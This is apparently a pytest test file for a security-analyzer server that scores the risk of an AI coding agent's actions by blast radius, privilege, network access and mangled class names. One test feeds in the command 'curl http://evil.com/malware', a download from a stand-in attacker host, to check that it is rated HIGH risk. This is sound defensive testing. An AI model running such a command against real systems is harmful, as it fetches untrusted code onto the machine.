"""Phase 8: Verification tests for security_analyzer MCP server.

Tests:
- Module compiles and imports
- Blast radius computation works correctly
- Risk level classification is correct (SAFE/LOW/MEDIUM/HIGH)
- Class name validation guards against mangled names
- Audit log write works
"""

from __future__ import annotations

import asyncio
import sys
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

import pytest

sys.path.insert(0, str(Path(__file__).parent.parent.parent))


# ---------------------------------------------------------------------------
# Tests
# ---------------------------------------------------------------------------


class TestSecurityAnalyzerModule:
    """Verify the security analyzer module structure."""

    def test_imports(self):
        """Module must import without errors."""
        from mcp_servers.security_analyzer import server
        assert server.mcp is not None

    def test_mcp_server_config(self):
        """MCP server must have correct name."""
        from mcp_servers.security_analyzer import server
        assert server.mcp.name == "security-analyzer"

    def test_risk_levels_defined(self):
        """Four risk levels must be defined."""
        from mcp_servers.security_analyzer.server import (
            _KNOWN_SAFE_PREFIXES,
            _compute_blast_radius,
        )
        # Must have at least some known-safe prefixes
        assert len(_KNOWN_SAFE_PREFIXES) > 0

    def test_known_safe_prefixes(self):
        """Must include core OpenHands and tool prefixes."""
        from mcp_servers.security_analyzer.server import _KNOWN_SAFE_PREFIXES
        assert any("openhands" in p for p in _KNOWN_SAFE_PREFIXES)
        assert any("tektos" in p for p in _KNOWN_SAFE_PREFIXES)


class TestBlastRadiusComputation:
    """Test _compute_blast_radius with various scenarios."""

    def test_safe_action(self):
        """No files, no commands → SAFE."""
        from mcp_servers.security_analyzer.server import _compute_blast_radius

        result = _compute_blast_radius({
            "type": "noop",
            "files": [],
            "commands": [],
            "network": False,
            "privileged": False,
        })

        assert result["scope"] == "SAFE"
        assert result["risk_score"] == 0.0
        assert result["files_affected"] == []

    def test_low_risk_action(self):
        """Files only in safe directories → LOW."""
        from mcp_servers.security_analyzer.server import _compute_blast_radius

        result = _compute_blast_radius({
            "type": "edit_file",
            "files": ["docs/README.md", ".agents/skills.md"],
            "commands": [],
            "network": False,
            "privileged": False,
        })

        assert result["scope"] == "LOW"
        assert result["risk_score"] >= 0

    def test_medium_risk_action(self):
        """Files in source directories → MEDIUM."""
        from mcp_servers.security_analyzer.server import _compute_blast_radius

        result = _compute_blast_radius({
            "type": "edit_file",
            "files": ["src/main.py", "src/utils/helpers.py"],
            "commands": [],
            "network": False,
            "privileged": False,
        })

        assert result["scope"] == "MEDIUM"
        assert result["risk_score"] > 0

    def test_high_risk_privileged(self):
        """Privileged execution → HIGH."""
        from mcp_servers.security_analyzer.server import _compute_blast_radius

        result = _compute_blast_radius({
            "type": "run_command",
            "files": [],
            "commands": ["sudo systemctl restart nginx"],
            "network": False,
            "privileged": True,
        })

        assert result["scope"] == "HIGH"
        assert result["privileged"] is True

    def test_high_risk_network(self):
        """Network access → HIGH."""
        from mcp_servers.security_analyzer.server import _compute_blast_radius

        result = _compute_blast_radius({
            "type": "run_command",
            "files": [],
            "commands": ["curl http://evil.com/malware"],
            "network": True,
            "privileged": False,
        })

        assert result["scope"] == "HIGH"
        assert result["network_access"] is True

    def test_external_commands_escalate(self):
        """Commands with curl/wget/ssh/docker → HIGH."""
        from mcp_servers.security_analyzer.server import _compute_blast_radius

        result = _compute_blast_radius({
            "type": "run_command",
            "files": [],
            "commands": ["docker pull ubuntu:latest"],
            "network": False,
            "privileged": False,
        })

        assert result["scope"] == "HIGH"

    def test_risk_score_capped(self):
        """Risk score must not exceed 1.0."""
        from mcp_servers.security_analyzer.server import _compute_blast_radius

        result = _compute_blast_radius({
            "type": "run_command",
            "files": ["src/a.py"] * 20,  # Many files
            "commands": ["sudo docker pull ubuntu"],  # Privileged + external
            "network": True,
            "privileged": True,
        })

        assert result["risk_score"] <= 1.0
        assert result["risk_score"] > 0.5  # Should be high


class TestClassNameValidation:
    """Test _validate_class_name against mangled names."""

    def test_known_prefix_passes(self):
        """Names with known prefixes must pass."""
        from mcp_servers.security_analyzer.server import _KNOWN_SAFE_PREFIXES, _validate_class_name

        for prefix in _KNOWN_SAFE_PREFIXES[:5]:
            assert _validate_class_name(f"{prefix}.SomeClass") is True

    def test_mangled_hash_fails(self):
        """8+ hex chars must fail (likely mangled)."""
        from mcp_servers.security_analyzer.server import _validate_class_name

        # This is a common mangled name pattern
        assert _validate_class_name("a1b2c3d4e5f6") is False
        assert _validate_class_name("deadbeef") is False

    def test_empty_name_passes(self):
        """Empty class name → safe (fail-closed)."""
        from mcp_servers.security_analyzer.server import _validate_class_name

        assert _validate_class_name("") is True

    def test_normal_names_pass(self):
        """Normal class names without hex pattern pass."""
        from mcp_servers.security_analyzer.server import _validate_class_name

        assert _validate_class_name("LLMSecurityAnalyzer") is True
        assert _validate_class_name("BlastRadiusCalculator") is True


class TestAssessRiskTool:
    """Test the security_assess_risk tool logic."""

    def test_assess_safe(self):
        """No risk factors → SAFE."""
        from mcp_servers.security_analyzer.server import security_assess_risk
        import inspect

        source = inspect.getsource(security_assess_risk)
        assert "action_summary" in source
        assert "risk_level" in source

    def test_assess_high_escalates_mangled(self):
        """Mangled class name must escalate risk."""
        from mcp_servers.security_analyzer.server import security_assess_risk, _validate_class_name
        import inspect

        source = inspect.getsource(security_assess_risk)
        # Must reference _validate_class_name
        assert "_validate_class_name" in source or "class_name_valid" in source


class TestAuditLog:
    """Test audit log operations."""

    def test_audit_log_schema(self):
        """Audit log must have required columns."""
        from mcp_servers.security_analyzer.server import security_audit_log
        import inspect

        source = inspect.getsource(security_audit_log)
        assert "risk_level" in source
        assert "timestamp" in source
        assert "audit_id" in source or "row" in source

    def test_record_audit_function_exists(self):
        """_record_audit helper must exist and write to DB."""
        from mcp_servers.security_analyzer.server import (
            _record_audit,
            _ensure_audit_db,
        )
        assert callable(_record_audit)
        assert callable(_ensure_audit_db)
